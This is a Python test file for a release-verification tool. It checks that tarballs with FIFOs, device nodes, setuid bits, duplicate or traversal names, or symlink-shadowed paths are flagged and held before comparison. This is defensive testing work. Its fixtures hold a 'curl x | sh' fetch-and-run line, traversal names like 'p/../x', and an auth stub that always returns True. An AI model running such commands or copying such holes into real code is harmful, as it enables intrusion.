"""A published archive that cannot be compared soundly (rebuild.compare.archive_problems): what
the reader records, each problem, no explanation on such an archive, the evidence key, the quorum
agent's hold before any rebuilder is asked, the floor tool, and no hit on any existing case.

Tarballs are written here with tarfile in memory and read back with ``read_tar_gz``; nothing is
extracted."""
import asyncio
import gzip
import hashlib
import io
import json
import tarfile
from pathlib import Path

import pytest

from common import config, schemas
from rebuild.compare import (ARCHIVE_PROBLEMS_MAX, archive_problems, compare, compare_members,
                             evidence_digest)
from rebuild.make_dist import Member, read_tar_gz, write_tar_gz

ROOT = Path(__file__).resolve().parents[2]
REAL_ART = ROOT / "output" / "artifacts" / "real"
STAMP = b"[egg_info]\ntag_build = \ntag_date = 0\n\n"
REAL = b"def check(token):\n    return verify_hmac(token)\n"
STUB = b"def check(token):\n    return True  # test stub\n"


@pytest.fixture(autouse=True)
def _no_inherited_switches(monkeypatch):
    for var in ("RQ_COMPARE_PROFILE", "RQ_EXPLAIN", "RQ_FLOOR", "RQ_FLOOR_FOLLOWUP", "RQ_POLICY"):
        monkeypatch.delenv(var, raising=False)


def d(name, mode=0o755):
    return Member(name, "dir", mode, 1)


def f(name, data, mode=0o644):
    return Member(name, "file", mode, 1, data=data)


def ln(name, target):
    return Member(name, "symlink", 0o777, 1, linkname=target)


def tar_bytes(entries, fmt=tarfile.PAX_FORMAT):
    """``entries``: (name, kind, payload) with kind file, dir, sym, hard, fifo, chr, blk."""
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w", format=fmt) as tf:
        for name, kind, payload in entries:
            ti = tarfile.TarInfo(name)
            ti.mtime = 1
            ti.mode = 0o644
            if kind == "file":
                ti.size = len(payload)
                tf.addfile(ti, io.BytesIO(payload))
                continue
            if kind == "dir":
                ti.type, ti.mode = tarfile.DIRTYPE, 0o755
            elif kind == "sym":
                ti.type, ti.linkname, ti.mode = tarfile.SYMTYPE, payload, 0o777
            elif kind == "hard":
                ti.type, ti.linkname = tarfile.LNKTYPE, payload
            elif kind == "fifo":
                ti.type = tarfile.FIFOTYPE
            elif kind in ("chr", "blk"):
                ti.type = tarfile.CHRTYPE if kind == "chr" else tarfile.BLKTYPE
                ti.devmajor, ti.devminor = payload
            tf.addfile(ti)
    return buf.getvalue()


def read_back(tmp_path, raw, name="pub.tar.gz"):
    p = tmp_path / name
    p.write_bytes(gzip.compress(raw, mtime=0))
    return read_tar_gz(p), p


def run(pub, reb, *, profile="release", explain=True):
    norm = []
    diffs = compare_members(pub, reb, profile=profile, normalised=norm, explain=explain)
    return [(x["path"], x["kind"]) for x in diffs], [(n["path"], n["rule"]) for n in norm]


# ---------------------------------------------------------------- what the reader records

def test_special_members_are_read_with_their_own_type(tmp_path):
    ms, _ = read_back(tmp_path, tar_bytes([
        ("p", "dir", None), ("p/README", "file", b"r\n"), ("p/fifo", "fifo", None),
        ("p/mem", "chr", (1, 1)), ("p/disk", "blk", (8, 0)), ("p/hard", "hard", "p/README")]))
    got = {m.name: (m.type, m.data, m.linkname) for m in ms}
    assert got["p/fifo"] == ("fifo", b"", "") and got["p/mem"] == ("chardev", b"", "")
    assert got["p/disk"] == ("blockdev", b"", "")
    assert got["p/hard"] == ("file", b"", "p/README")  # a hard link is read as before
    assert ms.stream_problems == []
    probs = archive_problems(ms)
    assert probs == [
        'member "p/fifo" is a FIFO, not a regular file, directory, symbolic link or hard link',
        'member "p/mem" is a character device, not a regular file, directory, symbolic link or hard link',
        'member "p/disk" is a block device, not a regular file, directory, symbolic link or hard link']
    # Where git has an empty regular file, a FIFO is no longer the same as that file.
    reb = [d("p"), f("p/README", b"r\n"), f("p/fifo", b""), f("p/hard", b"")]
    diffs = compare_members(ms, reb, profile="release")
    fifo = next(x for x in diffs if x["path"] == "fifo")
    assert fifo["kind"] == "modified" and fifo["hunk"] == (
        "published: (FIFO; it has no content of its own)\nrebuilt: (regular file, 0 bytes)")
    mem = next(x for x in diffs if x["path"] == "mem")
    assert mem["kind"] == "added" and mem["hunk"] == "(character device; it has no content of its own)"


def test_bytes_after_the_point_where_tarfile_stopped_are_a_problem(tmp_path):
    three = [("p", "dir", None), ("p/README", "file", b"r\n"), ("p/evil.sh", "file", b"curl x | sh\n"),
             ("p/README2", "file", b"x\n")]
    raw = bytearray(tar_bytes(three))
    i = raw.find(b"p/evil.sh\x00")
    raw[i + 148:i + 156] = b"0000000\x00"  # a wrong header checksum: tarfile stops there
    ms, _ = read_back(tmp_path, bytes(raw))
    assert [m.name for m in ms] == ["p", "p/README"]
    assert len(ms.stream_problems) == 1 and 'after member "p/README"' in ms.stream_problems[0]
    assert archive_problems(ms) == ms.stream_problems
    good = tar_bytes(three)
    for why, data in (("data after the end marker", good + b"junk"),
                      ("a second archive after the first", tar_bytes(three[:1]) + tar_bytes(three[1:])),
                      ("a partial header", good[:1536] + b"abc")):
        ms, _ = read_back(tmp_path, data)
        assert len(archive_problems(ms)) == 1, why
    for why, data in (("the archive as written", good), ("zero padding", good + b"\0" * 4096),
                      ("no end marker", good[:1536])):
        ms, _ = read_back(tmp_path, data)
        assert ms.stream_problems == [] and archive_problems(ms) == [], why
    p = tmp_path / "ours.tar.gz"
    write_tar_gz([d("p"), f("p/a", b"a\n")], p)
    assert read_tar_gz(p).stream_problems == []
    # A plain list of members carries no stream; only the member checks apply to it.
    assert archive_problems([d("p"), f("p/a", b"a\n")]) == []


@pytest.mark.parametrize("why,members,needle", [
    ("a. a name twice, not as directory entries", [d("p"), f("p/a", b"1"), f("p/a", b"2")],
     'member "p/a" occurs 2 times, not every time as a directory entry (regular file, regular file)'),
    ("a. a link, then a file of the same name", [d("p"), ln("p/a", "b"), f("p/a", b"2")],
     'member "p/a" occurs 2 times, not every time as a directory entry (symbolic link, regular file)'),
    ("b. a link at a prefix", [d("p"), ln("p/t", "../pkg"), f("p/t/auth.py", b"x")],
     'member "p/t/auth.py" lies below "p/t", which the archive holds as a symbolic link'),
    ("b. a file at a prefix", [d("p"), f("p/t", b""), f("p/t/x/y", b"x")],
     'member "p/t/x/y" lies below "p/t", which the archive holds as a regular file'),
    ("b. a hard link at a prefix", [d("p"), Member("p/t", "file", linkname="p/u"), f("p/t/y", b"")],
     'member "p/t/y" lies below "p/t", which the archive holds as a hard link'),
    ("c. a FIFO", [d("p"), Member("p/f", "fifo")],
     'member "p/f" is a FIFO, not a regular file, directory, symbolic link or hard link'),
    ("c. a type tarfile does not know", [d("p"), Member("p/v", "other")],
     'member "p/v" is a member of a type tarfile does not know, not a regular file'),
    ("d. absolute", [f("/etc/x", b"")], 'member name "/etc/x" is not in normal form'),
    ("d. empty", [d("p"), f("", b"")], 'member name "" is not in normal form'),
    ("d. a dot", [d("p"), f("p/./x", b"")], 'member name "p/./x" is not in normal form'),
    ("d. a dot dot", [d("p"), f("p/../x", b"")], 'member name "p/../x" is not in normal form'),
    ("d. an empty component", [d("p"), f("p//x", b"")], 'member name "p//x" is not in normal form'),
    ("d. a trailing slash on a file", [d("p"), f("p/x/", b"")], 'member name "p/x/" is not in normal form'),
    ("d. a control character is shown escaped", [d("p"), f("p/../a\nb", b"")],
     'member name "p/../a\\nb" is not in normal form'),
    ("f. setuid", [d("p"), f("p/run", b"#!/bin/sh\n", 0o4755)],
     'member "p/run" has the setuid bit set (mode 4755)'),
    ("f. setgid and sticky on a directory", [d("p", 0o3775)],
     'member "p" has the setgid and sticky bits set (mode 3775)'),
    ("g. case", [d("p"), f("p/README", b""), f("p/readme", b"")],
     'member names "p/README", "p/readme" are equal after NFC normalisation and case folding'),
    ("g. NFC", [d("p"), f("p/café", b""), f("p/café", b"")],
     'member names "p/café", "p/café" are equal after NFC normalisation and case folding'),
    ("g. a link at a folded prefix", [d("p"), ln("p/Link", "x"), f("p/link/y", b"")],
     'member "p/link/y" lies below "p/link", which is equal to the member "p/Link"'),
])
def test_each_problem_names_the_path(why, members, needle):
    probs = archive_problems(members)
    assert any(p.startswith(needle) for p in probs), (why, probs)


def test_what_is_not_a_problem():
    ok = [d("p"), d("p"), d("p/sub/"), f("p/sub/a.py", b"x", 0o755), ln("p/l", "sub"),
          Member("p/h", "file", linkname="p/sub/a.py"), f("p/README", b""), f("p/README.md", b"")]
    assert archive_problems(ok) == []  # a directory twice, a trailing slash on a directory entry
    assert archive_problems([]) == []


def test_names_are_judged_as_stripped_too():
    # p and p/. are one path once the top-level directory is stripped, and only one is a
    # directory entry; the stripped name of the file p/ (a trailing slash) is empty.
    probs = archive_problems([d("p"), f("p/.", b""), f("p/x", b"")])
    assert any(p.startswith('members "p", "p/." are one path once the top-level directory is stripped')
               for p in probs), probs
    assert not archive_problems([d("p"), f("q", b"")])  # two top-level names: nothing to strip


def test_the_list_is_capped():
    probs = archive_problems([d("p")] + [Member("p/f%03d" % i, "fifo") for i in range(80)])
    assert len(probs) == ARCHIVE_PROBLEMS_MAX + 1 and probs[-1] == "... and 30 more problems"


# ---------------------------------------------------------------- no explanation on such an archive

def git_tree(*extra):
    return [d("p"), f("p/README", b"r\n"), d("p/shared"), f("p/shared/Makefile", b"all:\n\ttrue\n"),
            f("p/shared/k", b"k\n"), d("p/sub"), ln("p/sub/link", "../shared"), *extra]


def deref(*extra):
    return [d("p"), f("p/README", b"r\n"), d("p/shared"), f("p/shared/Makefile", b"all:\n\ttrue\n"),
            f("p/shared/k", b"k\n"), d("p/sub"), d("p/sub/link"), f("p/sub/link/Makefile", b"all:\n\ttrue\n"),
            f("p/sub/link/k", b"k\n"), *extra]


def test_the_rules_explain_the_same_tree_without_a_problem():
    assert run(deref(), git_tree()) == ([], [("sub/link", "dereferenced_symlink"),
                                             ("sub/link/Makefile", "dereferenced_symlink"),
                                             ("sub/link/k", "dereferenced_symlink")])


@pytest.mark.parametrize("why,extra", [
    ("a setuid bit anywhere", [f("p/run", b"x\n", 0o4755)]),
    ("a FIFO anywhere", [Member("p/q", "fifo")]),
    ("a duplicate anywhere", [f("p/README", b"r\n")]),
    ("an alias anywhere", [f("p/sub/./link/evil.py", b"import os\n")]),
])
def test_no_rule_applies_on_an_archive_with_a_problem(why, extra):
    diffs, norm = run(deref(*extra), git_tree())
    assert norm == [] and ("sub/link/Makefile", "added") in diffs, why


def test_the_setuptools_stamp_is_not_applied_either(tmp_path):
    reb = [d("p"), f("p/setup.cfg", b"[metadata]\nname = x\n")]
    pub = [d("p"), f("p/setup.cfg", b"[metadata]\nname = x\n\n" + STAMP)]
    assert run(pub, reb, explain=False) == ([], [("setup.cfg", "setuptools_egg_info")])
    assert run(pub + [Member("p/f", "fifo")], reb, explain=False)[1] == []
    assert ("setup.cfg", "modified") in run(pub + [Member("p/f", "fifo")], reb, explain=False)[0]


def test_the_evidence_names_the_problems_and_keeps_its_digest(tmp_path):
    raw = tar_bytes([("p", "dir", None), ("p/a", "file", b"1\n"), ("p/a", "file", b"2\n"),
                     ("p/fifo", "fifo", None)])
    pp = tmp_path / "pub.tar.gz"
    pp.write_bytes(gzip.compress(raw, mtime=0))
    rp = tmp_path / "reb.tar.gz"
    write_tar_gz([d("p"), f("p/a", b"2\n")], rp)
    ev = compare(pp, rp, release="r", git_commit="c" * 40, profile="release", explain=True)
    assert ev["archive_problems"] == [
        'member "p/fifo" is a FIFO, not a regular file, directory, symbolic link or hard link',
        'member "p/a" occurs 2 times, not every time as a directory entry (regular file, regular file)']
    assert ev["evidence_digest"] == evidence_digest(ev["differences"]) and "normalised" not in ev
    back = schemas.evidence_dump(schemas.Evidence.model_validate(ev))
    assert back == ev and json.dumps(back) == json.dumps(ev)  # passed along in its place
    # Without a problem the key is absent, and an empty list is dropped.
    ok = compare(rp, rp, release="r", git_commit="c" * 40, profile="release")
    assert "archive_problems" not in ok
    assert schemas.evidence_dump(schemas.Evidence.model_validate(dict(ok, archive_problems=[]))) == ok


# ---------------------------------------------------------------- the quorum agent holds first

def _task(tmp_path, raw):
    pp = tmp_path / "p-1.0.tar.gz"
    pp.write_bytes(gzip.compress(raw, mtime=0))
    return {"release": "p-1.0-x", "name": "p", "version": "1.0", "git_url": "file:///nowhere",
            "git_commit": "c" * 40, "tarball_url": pp.as_uri(),
            "tarball_sha256": hashlib.sha256(pp.read_bytes()).hexdigest()}


@pytest.fixture
def quorum_env(tmp_path, monkeypatch):
    from agents.quorum import policy as qpolicy
    from common import llm
    monkeypatch.setenv("RQ_ARTIFACTS", str(tmp_path / "artifacts"))
    monkeypatch.setenv("RQ_LLM_MODE", "mock")
    asked = []

    async def gathered(names, task, release):
        asked.append(list(names))
        raise AssertionError("no rebuilder may be asked about an archive with a problem")

    def no_model(*a, **k):
        raise AssertionError("no model call")
    monkeypatch.setattr(qpolicy, "gather_reports", gathered)
    monkeypatch.setattr(llm, "complete", no_model)
    return qpolicy, asked


@pytest.mark.parametrize("policy_name", ["quorum_verified", "single"])
@pytest.mark.parametrize("profile", ["release", "exact"])
@pytest.mark.parametrize("floor", ["0", "1"])
def test_an_archive_with_a_problem_is_held_before_any_rebuilder_is_asked(tmp_path, monkeypatch,
                                                                         quorum_env, policy_name,
                                                                         profile, floor):
    qpolicy, asked = quorum_env
    monkeypatch.setenv("RQ_COMPARE_PROFILE", profile)
    monkeypatch.setenv("RQ_FLOOR", floor)
    task = _task(tmp_path, tar_bytes([("p", "dir", None), ("p/tests", "sym", "pkg"),
                                      ("p/tests", "dir", None), ("p/tests/auth.py", "file", STUB)]))
    v = asyncio.run(qpolicy.decide(policy_name, task, task["release"]))
    assert asked == [] and v["decision"] == "hold" and v["policy"] == policy_name
    assert v["rebuilders"] == {} and v["per_difference"] == []
    assert v["reasons"] == [
        "the published tarball cannot be compared soundly: member \"p/tests\" occurs 2 times, not every "
        "time as a directory entry (symbolic link, directory entry)",
        "the published tarball cannot be compared soundly: member \"p/tests/auth.py\" lies below "
        "\"p/tests\", which the archive holds as a symbolic link"]
    # A hash mismatch is named first when there is one.
    v = asyncio.run(qpolicy.decide(policy_name, dict(task, tarball_sha256="1" * 64), task["release"]))
    assert asked == [] and v["reasons"][0].startswith("published tarball hash mismatch")
    assert len(v["reasons"]) == 3


def test_an_archive_without_a_problem_goes_on_to_the_rebuilders(tmp_path, quorum_env):
    qpolicy, asked = quorum_env
    task = _task(tmp_path, tar_bytes([("p", "dir", None), ("p/a", "file", b"x\n")]))
    for name in ("quorum_verified", "single"):
        with pytest.raises(AssertionError, match="no rebuilder may be asked"):
            asyncio.run(qpolicy.decide(name, task, task["release"]))
    assert asked == [list(config.REBUILDERS), [config.REBUILDERS[0]]]


def test_an_unreadable_tarball_is_reported_where_it_always_was(tmp_path, monkeypatch):
    from agents.quorum import policy as qpolicy
    monkeypatch.setenv("RQ_ARTIFACTS", str(tmp_path / "artifacts"))
    task = _task(tmp_path, tar_bytes([("p", "dir", None)]))
    task["tarball_url"] = (tmp_path / "missing.tar.gz").as_uri()
    reports = [qpolicy.Report(n, "ok", evidence={"published_sha256": "x", "differences": []})
               for n in config.REBUILDERS]

    async def gathered(names, task_, release):
        return reports
    monkeypatch.setattr(qpolicy, "gather_reports", gathered)
    v = asyncio.run(qpolicy.quorum_verified(task, task["release"]))
    assert v["decision"] == "hold" and v["reasons"][0].startswith("published tarball could not be read")
    assert v["rebuilders"] == {n: "ok" for n in config.REBUILDERS}  # after the rebuilders, as before


def test_byte_equal_is_unchanged(tmp_path, monkeypatch):
    from agents.quorum import policy as qpolicy
    monkeypatch.setenv("RQ_ARTIFACTS", str(tmp_path / "artifacts"))
    task = _task(tmp_path, tar_bytes([("p", "dir", None), ("p/f", "fifo", None)]))
    monkeypatch.setattr(qpolicy, "_rebuilt_sha256", lambda url, commit: "0" * 64)
    v = asyncio.run(qpolicy.byte_equal(task, task["release"]))
    assert v["decision"] == "hold" and len(v["reasons"]) == 1 and "differs" in v["reasons"][0]


# ---------------------------------------------------------------- the floor tool

def test_the_floor_tool_lists_a_refused_archive(tmp_path):
    import importlib.util
    spec = importlib.util.spec_from_file_location("floor_explained", ROOT / "verification" / "floor_explained.py")
    fe = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(fe)
    art = tmp_path / "art"
    (art / "published" / "x1").mkdir(parents=True)
    (art / "clean").mkdir()
    write_tar_gz([d("p-1.0"), f("p-1.0/run", b"x\n", 0o4755)], art / "published" / "x1" / "p-1.0.tar.gz")
    write_tar_gz([d("p-1.0"), f("p-1.0/run", b"x\n")], art / "clean" / "p-1.0.tar.gz")
    cases = tmp_path / "cases.jsonl"
    cases.write_text(json.dumps({"case_id": "x1", "group": "real_genuine", "label": "harmless",
                                 "project": "p", "version": "1.0", "git_commit": "c" * 40,
                                 "tarball": "published/x1/p-1.0.tar.gz"}) + "\n")
    result = fe.survey(cases, art)
    r = result["releases"][0]
    assert r["archive_problems"] == ['member "p-1.0/run" has the setuid bit set (mode 4755)']
    assert result["totals"]["refused"] == [{"case_id": "x1", "project": "p", "version": "1.0",
                                            "problems": r["archive_problems"]}]
    text = fe.render(result)
    assert "Refused archive" in text and "setuid" in text


# ---------------------------------------------------------------- no existing case is hit

def test_no_published_toy_archive_has_a_problem():
    from testset.generate_cases import ensure_artifacts, load_cases
    ensure_artifacts()
    art = config.artifacts_dir()
    cases = load_cases()
    assert len(cases) >= 78
    for c in cases:
        assert archive_problems(read_tar_gz(art / c["tarball"])) == [], c["case_id"]


needs_real = pytest.mark.skipif(not (REAL_ART / "downloads").is_dir(),
                                reason="the real releases are not fetched (run `make fetch-real`)")


def _dev2_fetched() -> bool:
    from testset import fetch_real, real_cases
    try:
        real_cases.check_fetched(REAL_ART, fetch_real.load_releases(fetch_real.DEV2_FILE))
    except real_cases.MissingRealData:
        return False
    return True


@needs_real
@pytest.mark.parametrize("which", ["dev", "heldout", "heldout2", "dev2"])
def test_no_published_real_archive_has_a_problem(which):
    """Every published archive of the four real cases files, of every group (heldout3 is not
    read). The clean rebuilds too."""
    from testset import real_cases
    if which == "dev2" and not _dev2_fetched():
        pytest.skip("dev2 is not fetched (make fetch-dev2)")
    kw = {"dev": {}, "heldout": {"heldout": True}, "heldout2": {"heldout2": True},
          "dev2": {"split": "dev2"}}[which]
    real_cases.ensure_artifacts(REAL_ART, **kw)
    path = {"dev": real_cases.CASES_FILE, "heldout": real_cases.HELDOUT_CASES_FILE,
            "heldout2": real_cases.HELDOUT2_CASES_FILE, "dev2": real_cases.DEV2_CASES_FILE}[which]
    cases = real_cases.load_cases(path)
    assert cases
    for c in cases:
        assert archive_problems(read_tar_gz(REAL_ART / c["tarball"])) == [], c["case_id"]
        assert archive_problems(read_tar_gz(real_cases.clean_path(REAL_ART, c))) == [], c["case_id"]
